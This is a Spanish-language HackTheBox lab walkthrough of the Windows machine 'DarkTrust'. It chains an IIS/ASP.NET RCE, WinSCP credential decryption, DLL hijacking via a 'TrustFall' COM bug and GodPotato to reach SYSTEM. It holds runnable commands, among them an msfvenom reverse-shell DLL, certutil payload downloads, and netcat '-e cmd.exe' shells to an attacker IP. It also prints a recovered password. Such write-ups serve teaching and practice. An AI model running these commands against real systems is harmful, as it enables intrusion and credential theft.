---
tags:
  - hackthebox
  - windows
  - active-directory
  - iis
  - pentest
difficulty: Media
os: Windows
---

# DarkTrust (Windows — Dificultad Media)

> [!info] Resumen
> Máquina Windows en la que se explota una vulnerabilidad RCE no autenticada en IIS/ASP.NET (**CVE-2026-142748**, *NemesIIS*) para obtener acceso inicial. A partir de ahí se realiza movimiento lateral gracias a unas credenciales guardadas en WinSCP y, finalmente, se escala a `NT AUTHORITY\SYSTEM` encadenando **CVE-2026-88235** (*TrustFall*) con **GodPotato**.

## 1. Reconocimiento

### 1.1 Escaneo de puertos (Nmap)

Comenzamos con un escaneo rápido de todos los puertos TCP:

```bash
sudo nmap -sS -T4 -p- --min-rate 1000 10.129.236.31 -oG ports
```

Resultado:

```
Nmap scan report for 10.129.236.31 (10.129.236.31)
Host is up (0.18s latency).
Not shown: 65533 filtered tcp ports (no-response)
PORT     STATE SERVICE
443/tcp  open  https
3389/tcp open  ms-wbt-server

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 124.26 seconds
           Raw packets sent: 131158 (5.771MB) | Rcvd: 90 (3.944KB)
```

Solo dos puertos abiertos: **443 (HTTPS)** y **3389 (RDP)**. Lanzamos un escaneo de detección de servicios y versiones sobre ambos:

```bash
sudo nmap -sCV -Pn -n -p 443,3389 -oN targets
```

Resultado:

```
PORT     STATE SERVICE       VERSION
443/tcp  open  ssl/https?
| tls-alpn:
|   h2
|_  http/1.1
| ssl-cert: Subject: commonName=DarkTrust
| Subject Alternative Name: DNS:DarkTrust
| Issuer: commonName=DarkTrust
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-10T05:40:49
| Not valid after:  2126-12-10T05:50:44
| MD5:     78f7 2130 512e 413c 65f3 da98 4bd8 12db
| SHA-1:   58c7 e9ea ada3 a0ff 64c7 baca f12f af44 3141 e3f2
|_SHA-256: 8b3d 25a0 f004 e6f3 b8c0 4d85 cdc5 755c 2a46 4327 179f ec90 4070 43ab f2c5 de8e
|_ssl-date: TLS randomness does not represent time
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=DarkTrust
| Issuer: commonName=DarkTrust
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-08T15:20:03
| Not valid after:  2027-06-09T15:20:03
| MD5:     7960 8a6c 343c 3d49 ff09 b51f f686 8c90
| SHA-1:   002c 4f61 d944 63b1 4f85 9ba5 a387 2284 e64e 92eb
|_SHA-256: 91e3 c440 9933 863c 0a9d 51bc 26af deba 637e 4422 8893 8332 b675 90f2 b904 f272
|_ssl-date: TLS randomness does not represent time
| rdp-ntlm-info:
|   Target_Name: DARKTRUST
|   NetBIOS_Domain_Name: DARKTRUST
|   NetBIOS_Computer_Name: DARKTRUST
|   DNS_Domain_Name: DarkTrust
|   DNS_Computer_Name: DarkTrust
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-17T19:38:37+00:00
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

El script `rdp-ntlm-info` del puerto 3389 revela `Product_Version: 10.0.26100`, versión de build que corresponde a **Windows Server 2025**. También obtenemos el nombre de host **DARKTRUST**.

Al visitar `https://10.129.236.31`, la extensión **Wappalyzer** confirma que estamos ante un servidor **IIS 10.0**. Lo comprobamos de forma más cómoda con `whatweb`:

```bash
whatweb https://10.129.236.31
```

Resultado:

```
https://10.129.236.31 [200 OK] ASP_NET[4.0.30319], Country[RESERVED][ZZ], Email[inquiries@darktrust.com], HTML5, HTTPServer[Microsoft-IIS/10.0], IP[10.129.236.31], Microsoft-IIS[10.0], Title[DarkTrust Advisory], X-Powered-By[ASP.NET]
```

Confirmado: **Microsoft-IIS/10.0** sobre **ASP.NET 4.0.30319**.

### 1.2 Enumeración web

Al navegar por la página solo encontramos un aviso estático, sin más contenido explotable a simple vista. Nos orientamos entonces a buscar vulnerabilidades recientes para **IIS** y el **.NET Framework**.

## 2. Explotación inicial — CVE-2026-142748 ("NemesIIS")

La búsqueda nos lleva al **CVE-2026-142748**, apodado **NemesIIS**: una RCE no autenticada en ASP.NET sobre .NET Framework, resultado de encadenar un *path traversal* con un puntero obsoleto en el reescritor de URLs de sesión sin cookies, y una inyección de código vía *codegen* sin sanitizar que permite cargar un ensamblado .NET en memoria.

> [!note] Origen de la vulnerabilidad
> Descubierta por **Adam Kues** (Searchlight Cyber) y reportada conjuntamente con **OpenAI**. Microsoft la parcheó el **8 de diciembre**.

Vamos por partes:

### 2.1 Path traversal mediante normalización de múltiples puntos

En aplicaciones ASP.NET dirigidas a versiones de *Framework* inferiores a la **4.6.2** (curiosamente la versión predeterminada para la mayoría de instalaciones), la normalización de rutas heredada colapsa los segmentos de múltiples puntos: `....` se convierte en algo que HTTP.sys e IIS tratan como un nombre de directorio ordinario y dejan pasar, pero que ASP.NET resuelve como un *traversal* al directorio padre.

La comprobación secundaria de validación de rutas recurre a una comparación mucho más simple en rutas de más de 259 caracteres, por lo que rellenar la URL más allá de esa longitud evade dicha comprobación.

### 2.2 Puntero obsoleto en el reescritor de sesión sin cookies

ASP.NET admite incrustar identificadores de sesión en la ruta de la URL con el formato `/(S(sessionid))/pagina.aspx`. El *rewriter* de URL registra un desplazamiento `savedQuery` la primera vez que encuentra un `?`, pero cuando los segmentos `...` eliminan directorios de salida, el puntero de escritura retrocede mientras el desplazamiento de la *query* permanece fijo.

Esto provoca que los segmentos de *traversal* que HTTP.sys validó como texto de *query* terminen formando parte de la ruta de la petición. Un token mínimo como `/(X(A))/` combinado con una secuencia `..?` es suficiente para empujar los caracteres de *traversal* más allá de la validación.

### 2.3 Inyección de código mediante *codegen* de VB.NET

El *traversal* alcanza un `default.aspx` del almacén de componentes **WinSxS**, presente en toda instalación de .NET Framework 4.x. Cuando ASP.NET compila esta página, escribe la ruta completa de la petición dentro de una directiva `#ExternalSource` de VB.NET sin escaparla.

Usando separadores de línea Unicode y comillas dobles rizadas (`U+201C` / `U+201D`) en la URL, es posible salir de la directiva e inyectar código VB.NET que llama a `Assembly.Load` para descargar y ejecutar un ensamblado .NET desde un servidor controlado por el atacante.

El código inyectado se ejecuta como **inicializador de tipo estático**, es decir, antes de que ASP.NET lance su error de validación de rutas: el servidor devuelve un `500`, pero para entonces el payload ya se ejecutó en el proceso *worker* de IIS, bajo la identidad del *application pool*.

### 2.4 Explotación y obtención de la User Flag

Usamos una prueba de concepto pública que automatiza toda la cadena, apuntándola al objetivo con nuestra IP de VPN para el *callback* y el *listener*.

```bash
git clone https://github.com/dinosn/CVE-2026-142748-htb-lab
cd CVE-2026-142748-htb-lab
python3 poc.py --target https://10.129.236.83 --callback TU_IP_VPN:PUERTO --shell TU_IP_VPN:PUERTO_DIFERENTE --insecure
```

> [!tip]
> Se añade el parámetro `--insecure` para saltarnos la validación del certificado HTTPS autofirmado.

Salida:

```
[*] second stage on port 8000, shell listener on port 4444
[*] second stage fetched by 10.129.236.83
[*] request answered: 500 Internal Server Error
[*] shell connected from 10.129.236.83

[*] shell is up: type commands, exit-shell to close
C:\>
```

Estamos dentro. Nos dirigimos al escritorio del usuario `svc_web` y obtenemos la *user flag*:

```powershell
C:\Users>cd svc_web\Desktop
C:\Users\svc_web\Desktop>type user.txt
4*********************7
```

✅ **User flag obtenida.**

## 3. Movimiento lateral — Credenciales almacenadas de WinSCP

Enumerando el sistema de archivos, encontramos **WinSCP** instalado:

```powershell
C:\>dir "C:\Program Files\WinSCP\"
```

```
Volume in drive C has no label.
 Volume Serial Number is 8406-6C33

 Directory of C:\Program Files\WinSCP

12/09/2026  07:25 AM    <DIR>          .
12/09/2026  07:14 AM    <DIR>          ..
11/09/2026  03:22 PM            37,852 license.txt
11/09/2026  03:22 PM               361 readme.txt
11/11/2026  02:22 PM           248,512 WinSCP.com
11/11/2026  02:22 PM        20,417,088 WinSCP.exe
12/09/2026  07:26 AM             9,860 WinSCP.ini
               5 File(s)     20,713,673 bytes
               2 Dir(s)   9,033,400,320 bytes free
```

Junto al binario hay un archivo `WinSCP.ini`, el archivo de configuración de la aplicación. Lo leemos con `type`:

```powershell
type WinSCP.ini
```

Fragmento relevante:

```ini
[Configuration]
JumpList=sarah@dc.darktrust.htb

[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=A************************************************************************************3

.... etc.
```

WinSCP cifra las contraseñas guardadas con un esquema reversible basado en el usuario y el host. Para recuperarla instalamos **WinSCPPasswdExtractor**:

```bash
pipx install WinSCPPasswdExtractor
```

Copiamos el contenido del `.ini` a un archivo local y ejecutamos la herramienta:

```bash
WinSCPPasswdExtractor --path archivo.ini
```

Salida:

```
Looking for WinSCP creds in ini.ini...
WinSCP.ini file found in ini.ini. Extracting Credentials...
[=======WinSCP.ini=======]
=====Sessions\sarah@dc.darktrust.htb=====
HostName: dc.darktrust.htb
PortNumber: NO_PORT_FOUND
UserName: sarah
Password: eHZGymcLkQnN7!
PublicKeyFile: NO_PUBLIC_KEY
```

Recuperamos la contraseña en texto claro de **sarah**. Verificamos que es válida en el dominio con `netexec`:

```bash
nxc rdp 10.129.238.152 -u sarah -p 'e**********!'
```

Salida:

```
RDP         10.129.238.152  3389   DARKTRUST        [*] Windows 10 or Windows Server 2016 Build 26100 (name:DARKTRUST) (domain:DarkTrust) (nla:False)
RDP         10.129.238.152  3389   DARKTRUST        [+] DarkTrust\sarah:eHZGymcLkQnN7! (Pwn3d!)
```

**Contraseña válida.** :)

## 4. Escalada de privilegios

### 4.1 Acceso RDP como sarah

Nos conectamos por RDP:

```bash
xfreerdp /v:10.129.238.152 /u:sarah /p:'e************!' /cert:ignore
```

Se abre el escritorio de Windows Server; salimos de la sesión gráfica presionando ENTER y  seleccionando la opción **15** para obtener una shell. Comprobamos privilegios:

```powershell
whoami /priv
```

```
PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                    State
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking        Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set  Disabled
```

Sin privilegios especiales. Buscamos vulnerabilidades conocidas para esta build de **Windows Server 2025 (26100)**.

### 4.2 CVE-2026-88235 ("TrustFall")

Encontramos que el sistema es vulnerable a **CVE-2026-88235**, apodada **TrustFall**. La clase COM `CBS Session` se ejecuta como `LocalSystem` y puede ser activada por cualquier usuario con el SID **INTERACTIVE** (obtenido vía RDP). El método `createExternalTransformerExecutor` devuelve un objeto *executor* sin verificar al llamador, de modo que, proporcionando un manifiesto XML que referencia al *plugin* `CopyData`, es posible copiar archivos arbitrarios con privilegios de **SYSTEM**.

Descargamos y compilamos la PoC:

```bash
git clone https://github.com/crisprss/CVE-2026-88235
cd CVE-2026-88235/src
x86_64-w64-mingw32-gcc -o poc.exe poc.c -lole32 -luuid -municode
```

Esto genera `poc.exe`, que subiremos a la máquina víctima.

Como esta vulnerabilidad permite escribir archivos en el directorio protegido `System32\wbem` con privilegios de SYSTEM, preparamos un DLL maliciosa con `msfvenom`, nombrada igual que una DLL legítima del sistema (`tzres.dll`, la librería de recursos de zona horaria) para lograr ejecución mediante *DLL hijacking*:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=9001 -f dll -o tzres.dll
```

Donde:

| Parámetro                          | Descripción                                                      |
| ---------------------------------- | ---------------------------------------------------------------- |
| `-p windows/x64/shell_reverse_tcp` | Payload de shell inversa TCP (stageless) para Windows x64        |
| `LHOST=ATTACKER_IP`                | IP de la máquina atacante                                        |
| `LPORT=9001`                       | Puerto de escucha en la máquina atacante                         |
| `-f dll`                           | Formato de salida: DLL                                           |
| `-o tzres.dll`                     | Nombre de salida, idéntico al de la DLL legítima de zona horaria |

Salida:

```
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of dll file: 9216 bytes
Saved as: tzres.dll
```

Servimos ambos archivos (`poc.exe` y `tzres.dll`) desde nuestra máquina:

```bash
python -m http.server 8000
```

Y los descargamos en la máquina víctima con `certutil`:

```powershell
certutil -urlcache -split -f http://10.10.16.43:8000/poc.exe C:\Users\Public\poc.exe
certutil -urlcache -split -f http://10.10.16.43:8000/tzres.dll C:\Users\Public\tzres.dll
```

Salida (idéntica para ambos archivos):

```
**** Online ****
CertUtil: -URLCache command completed successfully.
```

> [!info]  `certutil`
> - `-urlcache`: gestiona la caché de URLs (permite descargar archivos vía HTTP/HTTPS).
> - `-split`: divide la descarga en partes, evitando problemas con archivos grandes y guardándolo como archivo independiente en la caché.
> - `-f`: fuerza la sobrescritura sin preguntar.

Desde la sesión RDP como **sarah** (que posee el SID *INTERACTIVE*), usamos TrustFall para copiar la DLL maliciosa al directorio `wbem`:

```powershell
C:\Users\Public\poc.exe copy --src C:\Users\Public\tzres.dll --dst C:\Windows\System32\wbem\tzres.dll
```

Salida:

```
[+] CBS Session created
[+] Executor initialized
[+] Manifest installed
[+] Committed - file copied successfully
```

Ponemos un *listener* en nuestra máquina atacante y forzamos la carga de la DLL ejecutando `systeminfo` (que internamente consulta la zona horaria y carga `tzres.dll`):

```bash
nc -nlvp 9001
```

```
Listening on 0.0.0.0 9001
```

Desde la sesión de sarah:

```powershell
systeminfo | Out-Null
```

En el *listener* del puerto 9001 recibimos la conexión:

```
C:\Windows\System32> whoami
nt authority\network service
```

Obtenemos una shell como `NT AUTHORITY\NETWORK SERVICE`, con el privilegio **SeImpersonatePrivilege** habilitado.

### 4.3 GodPotato → NT AUTHORITY\SYSTEM

Con `SeImpersonatePrivilege` disponible, podemos suplantar un token de SYSTEM usando **GodPotato**.

Descargamos GodPotato y `nc.exe` (Windows no trae *netcat* por defecto):

```bash
wget https://github.com/BeichenDream/GodPotato/releases/latest/download/GodPotato-NET4.exe
wget https://github.com/int0x33/nc.exe/raw/master/nc.exe
```

> [!note]
> Se usa específicamente la variante `GodPotato-NET4.exe`, que es la que funciona en este entorno (.NET Framework 4.x).

Servimos los archivos:

```bash
python -m http.server 8000
```

Y los descargamos en la máquina víctima:

```powershell
certutil -urlcache -split -f http://10.10.16.43:8000/GodPotato-NET4.exe C:\Users\Public\gp.exe
certutil -urlcache -split -f http://10.10.16.43:8000/nc.exe C:\Users\Public\nc.exe
```

Abrimos un nuevo *listener*:

```bash
nc -nlvp 9002
```

Y ejecutamos GodPotato indicándole que lance una shell inversa con `nc.exe`:

```powershell
C:\Users\Public\gp.exe -cmd "cmd /c C:\Users\Public\nc.exe 10.10.16.43 9002 -e cmd.exe"
```

Donde:

| Parámetro | Descripción |
|---|---|
| `C:\Users\Public\gp.exe` | Binario de GodPotato |
| `-cmd "..."` | Comando que GodPotato ejecutará con privilegios elevados (como SYSTEM) |
| `cmd /c` | Ejecuta el comando indicado y cierra la ventana al terminar |
| `C:\Users\Public\nc.exe` | Binario de netcat subido previamente |
| `10.10.16.43 9002` | IP y puerto de la máquina atacante |
| `-e cmd.exe` | Indica a netcat que ejecute `cmd.exe` al establecer la conexión |

En el *listener* del puerto 9002 obtenemos una shell como `NT AUTHORITY\SYSTEM`:

```
C:\Windows\system32>whoami
nt authority\system
```

### 4.4 Root Flag

```powershell
C:\Windows\system32>type "C:\Users\Administrator\Desktop\root.txt"
5*************************1
```

**Root flag obtenida.** :D


---

## 5. Árbol de pasos del ataque

```mermaid
graph TD
    A[Escaneo Nmap<br>443/HTTPS + 3389/RDP] --> B[Enumeración de servicios<br>IIS 10.0 + ASP.NET + Windows Server 2025]
    B --> C[Enumeración web<br>Página estática de aviso]
    C --> D[CVE-2026-142748 'NemesIIS'<br>RCE no autenticada en IIS/ASP.NET]
    D --> D1[Path traversal<br>normalización de múltiples puntos]
    D --> D2[Puntero obsoleto en rewriter<br>de sesión sin cookies]
    D --> D3[Inyección VB.NET vía codegen<br>Assembly.Load]
    D1 --> E[Shell inicial<br>svc_web / application pool]
    D2 --> E
    D3 --> E
    E --> F[User Flag ✅]
    E --> G[Enumeración local<br>WinSCP.ini encontrado]
    G --> H[WinSCPPasswdExtractor<br>credenciales de sarah en claro]
    H --> I[Verificación con netexec<br>RDP válido como sarah]
    I --> J[Acceso RDP como sarah<br>SID INTERACTIVE]
    J --> K[CVE-2026-88235 'TrustFall'<br>CBS Session COM abuse]
    K --> L[DLL hijacking<br>tzres.dll en System32\wbem]
    L --> M[Trigger: systeminfo<br>carga tzres.dll]
    M --> N[Shell como NETWORK SERVICE<br>SeImpersonatePrivilege]
    N --> O[GodPotato<br>abuso de SeImpersonatePrivilege]
    O --> P[Shell como NT AUTHORITY\SYSTEM]
    P --> Q[Root Flag ✅]
```
